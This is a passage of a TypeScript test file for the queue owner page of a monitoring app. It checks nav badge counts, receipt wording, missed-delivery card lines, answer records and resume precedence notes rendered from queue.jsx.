// Queue owner page: the nav slot, card precedence text, resume records and the card controls, read from the shipped
// queue.jsx through test/lib/render-screen.ts.
// "spec §N" in this file = the Queue desk design spec, clauded-docs 44063 (Atrium Monitor documents, outside the repo).
//
// Runner: npx tsx --test test/queue.owner-page.client.test.ts

import test, { describe } from "node:test";
import assert from "node:assert/strict";
import { randomUUID } from "node:crypto";
import vm from "node:vm";
import { fileURLToPath } from "node:url";
import { dirname, resolve } from "node:path";
import { imageUploadQuerySchema, messageBodySchema, ownerOrdersQuerySchema, replyBodySchema } from "../src/server/queue/schemas.js";
import { getImageFacts } from "../src/server/queue/image-format.js";
import { IMAGE_BYTES_MAX } from "../src/server/queue/images.js";
import { getLineDisplay, getLineHash } from "../src/server/queue/scan-approvals.js";
import { getSessionIdPrefix } from "../src/server/queue/owner-views.js";
import { collectText, createStatefulReact, findNodes, loadScreenModule as loadModule, renderScreen, type RenderedNode } from "./lib/render-screen.js";
import { FIXTURE_NOW, FIXTURE_SESSION_IDS, SCAN_ITEM_BODY, getRelayThreadFixture, withKey, withSenderKey } from "./lib/queue-render-fixtures.js";

const __dirname = dirname(fileURLToPath(import.meta.url));
const QUEUE_SRC = resolve(__dirname, "../public/src/screens/queue.jsx");
const LINE_SRC = resolve(__dirname, "../public/src/screens/queue-line.jsx");
const UI_SRC = resolve(__dirname, "../public/src/ui.jsx");
// what a browser window carries and each read of the page takes for its time limit
const loadScreenModule: typeof loadModule = (src, globals, neighbours) => loadModule(src, { AbortController, setTimeout, clearTimeout, ...globals }, neighbours);
const realUiModule = (await loadScreenModule(UI_SRC)) as { UI: Record<string, unknown>; React: { createElement: (t: unknown, p: unknown) => unknown } };
const realUi = realUiModule.UI;
// every expected clock time and day band below is written in Asia/Seoul → seed it, as a health read from a machine there would
(realUi.setDisplayTimezone as (zone: string) => void)("Asia/Seoul");
const realUiReact = realUiModule.React;

// the rail's box is read as the input assistive technology meets → the shared Checkbox renders for real
const REAL_ATOMS = new Set(["Checkbox"]);

// window.UI stub — components resolve to transparent host elements; helpers and constants stay real.
function uiStub(): unknown {
  return new Proxy(
    {},
    {
      get: (_target, name: string) =>
        (!/^[A-Z][a-z]/.test(name) || REAL_ATOMS.has(name)) && name in realUi
          ? realUi[name]
          : Object.defineProperty((props: Record<string, unknown>) => ({ __element: true, type: "ui-atom", props: { ...props, atom: name } }), "name", {
              value: name,
            }),
      has: () => true,
    },
  );
}

type Component = (props: unknown) => unknown;
interface ScreenModule {
  React: { createElement: (t: unknown, p: unknown, ...children: unknown[]) => unknown };
  [name: string]: unknown;
}
type Busy = Map<number, { isBusy: boolean; error: string | null }>;

const screen = (await loadScreenModule(QUEUE_SRC, {
  URLSearchParams,
  window: { UI: uiStub(), location: { hash: "#queue" }, history: { replaceState: () => undefined } },
}, [LINE_SRC])) as ScreenModule;
// vm-realm values → this realm's prototypes, so deepEqual compares content
const getPlain = <T>(value: T): T => (value === undefined ? value : JSON.parse(JSON.stringify(value)));
// the page's busy state (queue.busy) with one item's act refused
const getRefusedBusy = (id: number, error: string): Busy => new Map([[id, { isBusy: false, error }]]);
const call = <T>(name: string, ...args: unknown[]): T => getPlain((screen[name] as (...a: unknown[]) => T)(...args));
const render = (name: string, props: unknown): RenderedNode => renderScreen(screen.React.createElement(screen[name] as Component, props)) as RenderedNode;
// spec §12.6: a sentence the page shows holds at most 12 words — a command or id counts as one, a lone mark (`·`, `/`, `+`) as none
const SENTENCE_WORDS_MAX = 12;
const getLongSentences = (texts: string[]) => texts.flatMap((text) => text.split(/(?<=[.?!])\s+/)).filter((sentence) => sentence.split(/\s+/).filter((word) => /[\p{L}\p{N}<]/u.test(word)).length > SENTENCE_WORDS_MAX);
const getNoteText = (parts: Array<string | { machine: string }>) => parts.map((part) => (typeof part === "string" ? part : "<command>")).join("");

const SESSION_ID = "6f1c2a9e-4b7d-4e21-9a3f-0c5d8e7b1a42";
const CLI_PATH = "/Volumes/tools/atrium/scripts/atrium-queue.sh";

function buildSession(overrides: Record<string, unknown> = {}) {
  const session = {
    id: SESSION_ID,
    name: "glass-atrium",
    isNameRegistered: true,
    profileLabel: "work-dev",
    cwd: "/Users/owner/Desktop/git/glass-atrium",
    cwdTail: "git/glass-atrium",
    configDir: null,
    state: "exited",
    isWaiting: false,
    permissionHint: "default",
    marker: null,
    ...overrides,
  };
  return withKey({ sessionIdPrefix: getSessionIdPrefix(String(session.id)), ...session });
}

function buildItem(overrides: Record<string, unknown> = {}) {
  return {
    id: 41,
    kind: "decision",
    title: "Pick the migration order",
    body: "Two orders keep the shadow DB green.",
    linkedDocIds: [],
    options: [
      { code: "R1", label: "Schema first", pros: "one deploy", cons: "longer lock" },
      { code: "R2", label: "Data first", pros: "short lock", cons: "two deploys" },
    ],
    recommendedCode: "R2",
    isApprovalClass: false,
    status: "open",
    queuePosition: 7,
    deferCount: 0,
    nextAttempt: 1,
    answer: { code: null, text: null },
    askedAt: "2026-11-10T06:12:43.518Z",
    answeredAt: null,
    deliveredAt: null,
    session: buildSession(),
    resumes: [],
    misses: { count: 0, lastAt: null },
    isDeliveryWindowOpen: overrides.status === "delivering",
    deviation: null,
    skipReason: null,
    canResend: false,
    ...overrides,
  };
}

// an item's missed deliveries as the owner view carries them, the last window closed at 2026-11-12 13:05 KST
const buildMisses = (count: number) => ({ misses: { count, lastAt: "2026-11-12T04:05:17.482Z" } });

function buildQueue(overrides: Record<string, unknown> = {}) {
  const calls: unknown[][] = [];
  const record = (name: string) => (...args: unknown[]) => calls.push([name, ...args]);
  return {
    calls,
    queue: {
      busy: new Map(),
      drafts: {},
      setDraft: record("setDraft"),
      later: record("later"),
      send: record("send"),
      answerItem: record("answerItem"),
      settle: record("settle"),
      selectRow: record("selectRow"),
      sessions: buildSessions(),
      orders: buildOrders({ focus: record("focusOrders") }),
      reload: record("reload"),
      back: record("back"),
      list: { status: "ready", data: { items: [], nextCursor: null }, newIds: [] },
      done: { thread: { status: "ready", hasRead: true, items: [], nextCursor: null, error: null, refusals: [] }, read: record("readDone"), showEarlier: record("moreDone"), reread: record("rereadDone") },
      relays: { thread: { status: "ready", hasRead: true, items: [], nextCursor: null, error: null, refusals: [], refusalCutAt: null }, read: record("readRelays"), showEarlier: record("moreRelays"), reread: record("rereadRelays") },
      steps: { index: 0, count: 1, prevId: null, nextId: null },
      sheet: { kind: "none", id: null },
      ...overrides,
    },
  };
}

// the queue with a loaded list, its bands and the first row selected, as useQueueStateQ hands it to the desk
function withList(queue: Record<string, unknown>, items: unknown[], nextCursor: number | null = null) {
  const groups = call<Array<{ rows: Array<{ id: number }> }>>("getGroupsQ", items);
  return { ...queue, list: { status: "ready", data: { items, nextCursor }, newIds: [] }, filter: { profile: "" }, setFilter: () => undefined, groups, sheet: getSheet(groups, ""), selectedId: groups[0]?.rows[0]?.id ?? null, status: "" };
}

const getSheet = (groups: unknown, hashId: string) => call<{ id: number | null }>("getSheetStateQ", groups, hashId, null);

// the sheet is its own card markup → one tree holds its head, body and foot
const renderSheet = (props: unknown): RenderedNode => render("ItemSheetQ", props);
const byClass = (tree: RenderedNode, name: string) => findNodes(tree, (node) => String(node.props?.className ?? "").split(" ").includes(name));
// one line's text as the page shows it: inline parts joined as they sit, where collectText spaces every element apart
const getLineText = (node: RenderedNode | string): string => (typeof node === "string" ? node : node.children.map(getLineText).join(""));
const flat = (node: RenderedNode | string) => collectText(node).replace(/\s+/g, " ").trim();

// the page's own mark has one look wherever a sheet's head or From and To rows draw it: its own element, never words joined into a name's text
const SELF_MARK_CLASS = "queue-letter-self font-normal text-dim";
const getHeadMarksShape = (tree: RenderedNode) => {
  const places = [...byClass(tree, "card-head"), ...byClass(tree, "queue-option-sides")];
  const marks = places.flatMap((place) => findNodes(place, (node) => collectText(node).trim() === "(self-named)" && typeof node.props?.className === "string"));
  const said = places.reduce((count, place) => count + collectText(place).split("(self-named)").length - 1, 0);
  return { classes: [...new Set(marks.map((mark) => mark.props.className))], marks: marks.length, said };
};

// a name inside a sentence never breaks at its hyphen → each time the places say it, it sits in one NoWrap
const getUnbrokenShape = (places: RenderedNode[], name: string) => {
  const countOf = (node: RenderedNode) => collectText(node).split(name).length - 1;
  const kept = places.flatMap((place) => findNodes(place, (node) => node.props?.atom === "NoWrap" && collectText(node) === name));
  return { said: places.reduce((count, place) => count + countOf(place), 0), whole: kept.length };
};

// spec §5's block forms in one text: headings, three list levels, a table, a quote, a rule, a fence, a link and an image link
const EVERY_BLOCK_FORM = [
  "# 배포 65 결과", "### 세부", "- 첫째 **꼭**", "  - 둘째", "    - 셋째", "1. 번호", "| 항목 | 값 |", "|---|--:|", "| 테스트 | 3280 |",
  "> 인용한 줄", "---", "```", "const limit = 30;", "```", "[인계 문서](clauded-docs/39703) ![화면](https://example.com/a.png)",
].join("\n");
// each as-sent element's content: one string child in a dir="auto" element, else what stands in its place
const getAsSentTexts = (tree: RenderedNode) => byClass(tree, "prose-text--as-sent").map((node) => {
  const [child, ...rest] = node.children ?? [];
  if (node.props.dir !== "auto") return "no dir=auto";
  return typeof child === "string" && rest.length === 0 ? child : `${(node.children ?? []).length} children`;
});

// a button's name as assistive technology reads it: its label where it draws a glyph, else its words
const nameOf = (button: RenderedNode) => String(button.props["aria-label"] ?? collectText(button)).replace(/\s+/g, " ").trim();
const buttonLabelled = (tree: RenderedNode, label: string) => findNodes(tree, (node) => node.type === "button" && nameOf(node) === label);
// the sentences behind the "?" marks of a part, in drawn order, never printed beside them
const getHints = (tree: RenderedNode) => findNodes(tree, (node) => node.props?.atom === "CardInfo" && node.props.isHint === true).map((node) => collectText(node));

describe("queue nav slot", () => {
  const ready = (awaiting: number, deviations: number) => ({ status: "ready", data: { awaiting, deviations, oldestAgeSeconds: 120 } });
  const rows = [
    { name: "a count never read gives no slot, so no zero that was not loaded", countState: { status: "loading" }, expected: undefined },
    { name: "an unread count shows a question mark rather than a blank badge", countState: { status: "error" }, expected: ["?"] },
    { name: "nothing awaiting and nothing deviating gives no slot", countState: ready(0, 0), expected: undefined },
    { name: "deviations and items awaiting draw two counts, the deviations first", countState: ready(2, 1), expected: ["1", "2"] },
    { name: "deviations with nothing awaiting draw the deviation count alone", countState: ready(0, 3), expected: ["3"] },
    { name: "a count answer without numbers reads as unread", countState: { status: "ready", data: { rows: [] } }, expected: ["?"] },
  ];
  for (const row of rows) {
    test(row.name, () => {
      const slot = call<{ queue?: { badges: Array<{ badge: string; icon?: string }> } }>("getQueueNavBadge", row.countState);
      assert.deepEqual(slot.queue?.badges.map((badge) => badge.icon ?? badge.badge), row.expected);
    });
  }

  // one glyph names one number: only the deviation count is toned; each count's title is its spoken description
  const WARN_GLYPH = (realUi.TONE_GLYPH as Record<string, string>).warn;
  const factRows = [
    { name: "one of each", countState: ready(1, 1), expected: [["warn", WARN_GLYPH, "1 deviation open"], [undefined, undefined, "1 queue item awaiting you"]] },
    { name: "many of each", countState: ready(4, 2), expected: [["warn", WARN_GLYPH, "2 deviations open"], [undefined, undefined, "4 queue items awaiting you"]] },
    { name: "a failed read", countState: { status: "error" }, expected: [[undefined, undefined, "Queue count unavailable"]] },
  ];
  for (const row of factRows) {
    test(`each queue nav count names its own fact: ${row.name}`, () => {
      type Count = { badgeTone?: string; glyph?: string; title: string; description: string };
      const { badges } = call<{ queue: { badges: Count[] } }>("getQueueNavBadge", row.countState).queue;
      assert.deepEqual(badges.map((b) => [b.badgeTone, b.glyph, b.description]), row.expected);
      assert.deepEqual(badges.map((b) => b.title), badges.map((b) => b.description));
    });
  }

  // a background tab shows what waits; a count of nothing, or one not read, adds nothing to the title
  const titleRows = [
    { name: "items awaiting lead the title with their count", countState: ready(7, 0), expected: "(7) Queue · Atrium Monitor" },
    { name: "nothing awaiting leaves the count out", countState: ready(0, 0), expected: "Queue · Atrium Monitor" },
    { name: "a count not read yet leaves the count out", countState: { status: "loading" }, expected: "Queue · Atrium Monitor" },
    { name: "a failed count read leaves the count out", countState: { status: "error", data: { awaiting: 3, deviations: 0 } }, expected: "Queue · Atrium Monitor" },
  ];
  for (const row of titleRows) {
    test(`document title: ${row.name}`, () => assert.equal(call("getQueueTitle", row.countState, "Atrium Monitor"), row.expected));
  }
});

describe("Later", () => {
  test("Later moves the item to the end and keeps the others in queue order", () => {
    const items = [buildItem({ id: 1 }), buildItem({ id: 2, kind: "report" }), buildItem({ id: 3 })];
    const ids = (list: Array<{ id: number }>) => list.map((item) => item.id);
    assert.deepEqual(ids(call("putLaterQ", items, 1)), [2, 3, 1]);
    assert.deepEqual(ids(call("putLaterQ", items, 2)), [1, 3, 2]);
  });

  const kinds = [
    { name: "a decision's sheet offers Answer later", kind: "decision", label: "Answer later" },
    { name: "a report's sheet offers Read later", kind: "report", label: "Read later" },
  ];
  for (const row of kinds) {
    test(row.name, () => {
      const { calls, queue } = buildQueue();
      const tree = renderSheet({ item: buildItem({ id: 9, kind: row.kind }), queue });
      const [later] = buttonLabelled(tree, row.label);
      assert.ok(later, "Later button rendered");
      (later.props.onClick as () => void)();
      assert.deepEqual(getPlain(calls), [["later", 9]]);
    });
  }
});

describe("after Send the next awaiting item is found in list order", () => {
  const items = [buildItem({ id: 1 }), buildItem({ id: 2, status: "answered" }), buildItem({ id: 3 }), buildItem({ id: 4 })];
  const rows = [
    { name: "skips a row no longer awaiting", id: 1, expected: 3 },
    { name: "wraps to the first awaiting row from the last", id: 4, expected: 1 },
    { name: "no other awaiting row leaves the focus where it is", id: 1, list: [buildItem({ id: 1 }), buildItem({ id: 2, status: "answered" })], expected: null },
  ];
  for (const row of rows) test(row.name, () => assert.equal(call("getNextAwaitingIdQ", row.list ?? items, row.id), row.expected));
});

test("after Send the next open item the active filter shows takes the sheet, in band order", async () => {
  const module = (await loadScreenModule(QUEUE_SRC, {
    window: { UI: uiStub() },
    fetch: async () => ({ status: 200, json: async () => ({ ok: true }) }),
  })) as ScreenModule;
  const personal = buildSession({ id: "9b2e7c41-0d3a-4c55-8e1f-2a6b9c4d7e10", profileLabel: "personal" });
  const items = [buildItem({ id: 1 }), buildItem({ id: 4, kind: "report" }), buildItem({ id: 2, session: personal }), buildItem({ id: 3 })];
  const opened: unknown[] = [];
  const actions = (module.useQueueActionsQ as (deps: unknown) => { answerItem: (id: number, body: unknown) => Promise<void> })({
    groups: call("getGroupsQ", call("getVisibleItemsQ", items, { profile: "work-dev" })),
    setList: () => undefined,
    setDrafts: () => undefined,
    setStatus: () => undefined,
    openItem: (id: unknown) => opened.push(["open", id]),
    closeSheet: () => opened.push(["close"]),
    reload: () => undefined,
  });
  await actions.answerItem(1, { code: "R1" });
  assert.deepEqual(getPlain(opened), [["open", 3]]);
});

test("a draft held in page state reappears when its item is selected again", () => {
  const { queue } = buildQueue({ drafts: { 41: { text: "keep the shadow DB" } } });
  const tree = renderSheet({ item: buildItem(), queue });
  const [field] = findNodes(tree, (node) => node.type === "textarea");
  assert.equal(field?.props.value, "keep the shadow DB");
});

// one word per recipient: received, not yet, missed while it is still offered after a miss, or — only when the queue recorded it did not get there — not received
describe("receipt words", () => {
  // the facts render as a list of siblings → held in one host element, as the letterhead's slot holds them
  const factsText = (item: unknown) => collectText(renderScreen(screen.React.createElement("p", null, screen.React.createElement(screen.LetterheadFactsQ as Component, { item }))) as RenderedNode);
  const rows = [
    { name: "an acknowledged order is received", item: { status: "delivered", deliveredAt: "2026-11-12T12:28:04.311Z" }, word: "Received" },
    { name: "an answer waiting for its pull is not yet received", item: { status: "answered" }, word: "Not yet" },
    { name: "an order handed over and not acknowledged yet is not yet received", item: { status: "delivering" }, word: "Not yet" },
    { name: "a held order is not yet received", item: { status: "held", deviation: "held" }, word: "Not yet" },
    { name: "an order whose automatic resume is still to come is not yet received", item: { status: "resume_pending", deviation: "resume_pending" }, word: "Not yet" },
    { name: "an order its session never acknowledged is not received", item: { status: "unacked", deviation: "unacked", canResend: true, ...buildMisses(3) }, word: "Not received" },
    { name: "an unacknowledged order is not received while its session is marked for a resume", item: { status: "unacked", deviation: "unacked" }, word: "Not received" },
    { name: "an expired order is not received", item: { status: "expired", deviation: "expired", canResend: true }, word: "Not received" },
    { name: "an order whose automatic resume is used is not received", item: { status: "resume_pending", deviation: "resume_pending", canResend: true }, word: "Not received" },
    { name: "an answer to a live session that listens is not yet received", item: { status: "answered", session: buildSession({ state: "live", isWaiting: true }) }, word: "Not yet" },
    { name: "an answer to a live session that does not listen waits for its next turn", item: { status: "answered", session: buildSession({ state: "live", isWaiting: false }) }, word: "Next turn" },
    { name: "an answer to a not-reachable session is not reachable", item: { status: "answered", deviation: "session_not_reachable", session: buildSession({ state: "stale", isWaiting: false }) }, word: "Not reachable" },
    { name: "a held copy whose session does not listen waits for its next turn", item: { status: "held", deviation: "held", session: buildSession({ state: "live", isWaiting: false }) }, word: "Next turn" },
    { name: "a copy being handed over stays not yet whatever its session's last poll", item: { status: "delivering", session: buildSession({ state: "live", isWaiting: false }) }, word: "Not yet" },
    { name: "an ended session's answer, which an automatic resume will start, stays not yet", item: { status: "answered", session: buildSession({ state: "exited", isWaiting: false }) }, word: "Not yet" },
    { name: "a failure the queue recorded outranks a next turn", item: { status: "unacked", deviation: "unacked", canResend: true, session: buildSession({ state: "live", isWaiting: false }) }, word: "Not received" },
    { name: "an answer missed once and waiting for a session that listens is missed", item: { status: "answered", ...buildMisses(1), session: buildSession({ state: "live", isWaiting: true }) }, word: "Missed" },
    { name: "a miss outranks a next turn", item: { status: "answered", ...buildMisses(1), session: buildSession({ state: "live", isWaiting: false }) }, word: "Missed" },
    { name: "a miss outranks a session not reachable", item: { status: "answered", ...buildMisses(1), session: buildSession({ state: "stale", isWaiting: false }) }, word: "Missed" },
    { name: "an order handed over again after a miss stays missed", item: { status: "delivering", ...buildMisses(2), session: buildSession({ state: "live", isWaiting: true }) }, word: "Missed" },
    { name: "an order an ended session is restarted with after a miss is missed", item: { status: "delivering", ...buildMisses(1) }, word: "Missed" },
    { name: "an order missed before and waiting on an ended session stays not yet", item: { status: "resume_pending", deviation: "resume_pending", ...buildMisses(1) }, word: "Not yet" },
    { name: "an order missed before is received once acknowledged", item: { status: "delivered", deliveredAt: "2026-11-12T12:28:04.311Z", ...buildMisses(1) }, word: "Received" },
  ];
  const WORDS = [/\bReceived\b/, /Not yet/, /Next turn/, /Not reachable/, /Missed/, /Not received/];
  for (const row of rows) {
    test(row.name, () => {
      const item = buildItem({ kind: "message", answeredAt: "2026-11-12T12:26:40.118Z", ...row.item });
      const text = factsText(item);
      assert.deepEqual(WORDS.filter((word) => word.test(text)).map((word) => word.source.replace(/\\b/g, "")), [row.word], text);
    });
  }

  // spec §9.4: the same tag fill as Not yet, with a pause glyph before its word and the sentence in its title, never as visible text
  test("a not-listening receipt is the tag badge led by the solid pause glyph, its sentence in its title and for screen readers only", () => {
    const tree = render("RowFactsQ", { facts: [call("getReceiptFactQ", "nextTurn")] });
    const [badge] = findNodes(tree, (node) => node.props?.atom === "Badge");
    const [svg] = findNodes(badge as RenderedNode, (node) => node.type === "svg");
    // two bars filled in the badge's ink, no outline
    const bars = findNodes(svg as RenderedNode, (node) => node.type === "rect" && node.props.fill === "currentColor" && node.props.stroke === undefined);
    // the glyph, then the word, then the spoken sentence
    const [spoken] = findNodes(badge as RenderedNode, (node) => node.props?.className === "sr-only");
    assert.deepEqual(
      { fill: badge?.props.fill, title: badge?.props.title, glyph: bars.length, order: (badge?.children ?? []).map((child) => (typeof child === "string" ? child : (child.props?.atom ?? child.type))), spoken: collectText(spoken as RenderedNode) },
      { fill: "tag", title: "Next turn — delivers at its next turn end or restart", glyph: 2, order: ["svg", "Next turn", "span"], spoken: ", delivers at its next turn end or restart" },
    );
  });

  test("no surface names a deviation by its queue status", () => {
    const words = /Unacked|Held|Expired|Resume pending|Session not reachable|Delivery off/;
    for (const status of ["unacked", "held", "expired", "resume_pending"]) {
      const item = buildItem({ kind: "message", status, deviation: status, answeredAt: "2026-11-12T12:26:40.118Z" });
      const text = `${factsText(item)} ${collectText(render("CardStateQ", { item, cliPath: CLI_PATH }))}`;
      assert.doesNotMatch(text, words, text);
    }
  });

  // spec §4.2, §9.4: the fact column reads received of sent; the tag column counts what is not plain waiting, worst first
  const rollUps = [
    { name: "some copies received counts them", statuses: ["delivered", "answered", "delivering"], cells: { fact: "1 of 3", tags: [] } },
    { name: "every copy waiting reads none received and draws no tag", statuses: ["answered", "delivering", "held"], cells: { fact: "0 of 3", tags: [] } },
    { name: "a copy not received is counted in the tag column", statuses: ["delivered", "unacked", "answered"], cells: { fact: "1 of 3", tags: ["1 not received"] } },
    { name: "two copies whose sessions do not listen are counted in the tag column", statuses: ["answered:deaf", "answered:deaf"], cells: { fact: "0 of 2", tags: ["2 next turn"] } },
    { name: "a mixed order counts only the copy whose session does not listen", statuses: ["answered:listening", "answered:deaf"], cells: { fact: "0 of 2", tags: ["1 next turn"] } },
    { name: "not received stands before next turn", statuses: ["delivered", "answered:deaf", "unacked"], cells: { fact: "1 of 3", tags: ["1 not received", "1 next turn"] } },
    { name: "a missed copy stands after not received and before next turn", statuses: ["answered:deaf", "answered:listening:missed", "unacked"], cells: { fact: "0 of 3", tags: ["1 not received", "1 missed", "1 next turn"] } },
  ];
  // `status:deaf` → a live session that does not listen · `status:listening` → one that does · bare → an ended session · a third part → missed once
  const SESSION_OF: Record<string, Record<string, unknown>> = { deaf: { state: "live", isWaiting: false }, listening: { state: "live", isWaiting: true } };
  for (const row of rollUps) {
    test(`an order to several sessions rolls up its receipts: ${row.name}`, () => {
      const copies = row.statuses.map((entry, index) => {
        const [status, listen, miss] = entry.split(":");
        return buildItem({ id: 90 + index, kind: "message", status, sendId: "send-1", ...buildMisses(miss ? 1 : 0), answeredAt: "2026-11-12T12:26:40.118Z", session: buildSession({ id: randomUUID(), ...SESSION_OF[listen ?? ""] }) });
      });
      const cells = call<{ fact: string; tags: Array<{ word: string }> }>("getRowCellsQ", { item: copies[0], copies }, false);
      assert.deepEqual({ fact: cells.fact, tags: cells.tags.map((tag) => tag.word) }, row.cells);
    });
  }
});

describe("sheet state lines", () => {

  // an answered item waits for its session's pull → the owner learns whether a wait takes it, else how to pull it
  const pullRows = [
    { name: "a live session that listens picks the answer up on its own", status: "answered", session: { state: "live", isWaiting: true }, isWaitNamed: true, isDeafNamed: false, hasCommand: false },
    { name: "a live session that does not listen says so, then shows the pull command", status: "answered", session: { state: "live", isWaiting: false }, isWaitNamed: false, isDeafNamed: true, hasCommand: true },
    { name: "a not-reachable session that does not listen says so, with no pull command", status: "answered", session: { state: "stale", isWaiting: false }, isWaitNamed: false, isDeafNamed: true, hasCommand: false },
    { name: "an ended session is resumed, so no line shows", status: "answered", session: { state: "exited", isWaiting: false }, isWaitNamed: false, isDeafNamed: false, hasCommand: false },
    { name: "an unanswered item has nothing to pull", status: "open", session: { state: "live", isWaiting: false }, isWaitNamed: false, isDeafNamed: false, hasCommand: false },
  ];
  const DEAF_LINE = "glass-atrium gets this answer at its next turn. Restart it to deliver now.";
  for (const row of pullRows) {
    test(`pull line: ${row.name}`, () => {
      const text = collectText(render("CardStateQ", { item: buildItem({ status: row.status, session: buildSession(row.session) }), cliPath: CLI_PATH }));
      assert.equal(text.includes("The session is listening"), row.isWaitNamed, text);
      assert.equal(text.includes(DEAF_LINE), row.isDeafNamed, text);
      assert.equal(text.includes(`${CLI_PATH} pending`), row.hasCommand, text);
      if (row.isDeafNamed && row.hasCommand) assert.ok(text.indexOf(DEAF_LINE) < text.indexOf(`${CLI_PATH} pending`), text);
    });
  }

  // the whole card of an item its session missed: the miss, then where the item stands; Remove named only while the server allows it
  const MISSED_ONCE = "glass-atrium missed a delivery of this at 2026-11-12 13:05 KST.";
  const missedRows = [
    {
      name: "it waits for a session that listens", item: { status: "answered", canRemove: true, ...buildMisses(1) }, session: { state: "live", isWaiting: true },
      lines: [`${MISSED_ONCE} It waits for the next try; you can remove it.`, "The session is listening: it picks up this answer on its own."],
    },
    {
      name: "it waits for a session that does not listen", item: { status: "answered", canRemove: true, ...buildMisses(1) }, session: { state: "live", isWaiting: false },
      lines: [`${MISSED_ONCE} It waits for the next try; you can remove it.`, `Run in that session: ${CLI_PATH} pending`],
    },
    {
      name: "a new delivery is running", item: { status: "delivering", canRemove: true, ...buildMisses(2) }, session: { state: "live", isWaiting: true },
      lines: ["glass-atrium missed 2 deliveries of this, the last at 2026-11-12 13:05 KST. It is being delivered again; you can remove it."],
    },
    {
      name: "its ended session is being restarted with it", item: { status: "delivering", canRemove: false, ...buildMisses(1) }, session: { exitReason: "ended" },
      lines: ["glass-atrium ended.", `${MISSED_ONCE} It is being delivered again.`],
    },
    {
      name: "its session runs and the last delivery is over but not settled", item: { status: "delivering", isDeliveryWindowOpen: false, canRemove: true, ...buildMisses(1) }, session: { state: "live", isWaiting: true },
      lines: [MISSED_ONCE],
    },
    {
      name: "its session ended and the last delivery is over but not settled", item: { status: "delivering", isDeliveryWindowOpen: false, canRemove: true, ...buildMisses(1) }, session: { exitReason: "ended" },
      lines: ["glass-atrium ended.", MISSED_ONCE],
    },
    {
      name: "it waits on an ended session, whose card names no miss", item: { status: "resume_pending", canRemove: true, ...buildMisses(1) }, session: { exitReason: "ended" },
      lines: ["glass-atrium ended."],
    },
  ];
  for (const row of missedRows) {
    test(`a missed item's card: ${row.name}`, () => {
      const tree = render("CardStateQ", { item: buildItem({ ...row.item, session: buildSession(row.session) }), cliPath: CLI_PATH });
      assert.deepEqual(findNodes(tree, (node) => node.type === "p").map(getLineText), row.lines);
    });
  }

  test("while an ended session is restarted with an item it missed before, the sheet says it is delivered again and neither names nor draws Remove", () => {
    const session = buildSession({ exitReason: "ended", marker: { setAt: "2026-11-12T04:06:02.118Z", bgId: null } });
    const tree = renderSheet({ item: buildItem({ status: "delivering", answeredAt: "2026-11-12T03:54:40.118Z", canRemove: false, ...buildMisses(1), session }), queue: buildQueue().queue });
    const text = flat(tree);
    assert.deepEqual([text.includes(`${MISSED_ONCE} It is being delivered again.`), /remove/i.test(text), buttonLabelled(tree, "Remove").length], [true, false, 0], text);
  });

  const ANSWERED_AT = "2026-11-12T04:05:17.482Z";
  const answered = (overrides: Record<string, unknown>) => buildItem({ status: "delivered", answeredAt: ANSWERED_AT, isAnsweredOutside: false, ...overrides });
  // the record names when, by which route and on which request signal, in the letterhead time's title; only an unrecorded answer is a visible, flagged line
  const answerRows = [
    { name: "an answer on fetch metadata", item: answered({ answerRecord: { route: "answer", signal: "fetch_metadata" } }), words: ["Answered", "same-origin request"], isFlagged: false },
    { name: "a reply on the Origin header alone", item: answered({ kind: "report", answerRecord: { route: "reply", signal: "origin" } }), words: ["Replied", "Origin header"], isFlagged: false },
    { name: "an owner message", item: answered({ answerRecord: { route: "message", signal: "fetch_metadata" } }), words: ["Sent as a message"], isFlagged: false },
    { name: "an answer from before the record", item: answered({ answerRecord: { route: "answer", signal: "before_record" } }), words: ["Answered", "before answers were recorded"], isFlagged: false },
    { name: "an answer with no record", item: answered({ answerRecord: null, isAnsweredOutside: true }), words: ["Answered outside the Queue page"], isFlagged: true },
  ];
  for (const row of answerRows) {
    test(`answer record line: ${row.name}`, () => {
      const tree = render("CardStateQ", { item: row.item });
      const [time] = findNodes(render("LetterheadTimeQ", { item: row.item }), (node) => typeof node.props?.title === "string");
      const text = row.isFlagged ? collectText(tree) : String(time?.props.title);
      for (const word of row.words) assert.ok(text.includes(word), text);
      assert.ok(text.includes("2026-11-12 13:05 KST"), text);
      assert.equal(findNodes(tree, (node) => /\btext-warn\b/.test(String(node.props?.className ?? ""))).length, row.isFlagged ? 1 : 0, text);
    });
  }

  test("an item with no answer carries no answer record line", () => {
    const text = collectText(render("CardStateQ", { item: buildItem({ answerRecord: null, isAnsweredOutside: false }) }));
    assert.doesNotMatch(text, /Answered|Replied|Sent as/);
  });

  test("an approval-class decision's approval line says an approving answer approves the stated action once, with no terminal step, and describes Send answer", () => {
    const foot = (item: unknown) => render("SheetFootQ", { item, draft: {}, queue: buildQueue().queue, isBusy: false, error: null });
    const tree = foot(buildItem({ isApprovalClass: true }));
    const [line] = byClass(tree, "queue-approval-line");
    const [send] = buttonLabelled(tree, "Send answer");
    assert.equal(getLineText(line as RenderedNode), "ℹ Approves the action once. No terminal prompt.");
    assert.doesNotMatch(collectText(tree), /confirm once more/);
    assert.deepEqual([send?.props["aria-describedby"], byClass(foot(buildItem()), "queue-approval-line").length], [(line as RenderedNode).props.id, 0]);
  });
});

describe("sheet precedence notes", () => {
  const occupant = { profileLabel: "personal", cwdTail: "wt/owner-queue", sessionIdPrefix: "9b2e7c41" };
  // a note's parts: a string is prose, { machine } renders through MachineString
  const markedLine = [
    "Waiting on personal · wt/owner-queue · ",
    { machine: "9b2e7c41" },
    ", whose resume has not registered. This one waits until that session registers or is resumed. Without a sign, the wait ends after 30 minutes. It resumes by itself once that session ends.",
  ];
  const generic = ["another session is live or resuming in this worktree. This one resumes once it ends."];
  const capturedIdNote = [
    "It may still run under profile work-dev. Check it: ",
    { machine: "claude logs bg-7f3a" },
    ". Resume it in a terminal only after ",
    { machine: "claude stop bg-7f3a" },
    ".",
  ];
  const markedSession = (bgId: string | null, configDir: string | null = null) =>
    buildSession({ marker: { setAt: "2026-11-10T06:20:11.204Z", bgId }, configDir });
  const pending = (skipReason: unknown, extra: Record<string, unknown> = {}) => buildItem({ status: "resume_pending", skipReason, ...extra });
  const rows = [
    { name: "a used attempt asks for Resend", item: pending({ kind: "resume_used" }), expected: [["automatic resume used — Resend to try again"]] },
    { name: "a resume in flight shows no text", item: pending({ kind: "in_flight" }), expected: [] },
    { name: "no marked occupant gives the generic worktree line", item: pending({ kind: "shared_worktree", markedOccupants: [], hasUnmarkedOccupant: true }), expected: [generic] },
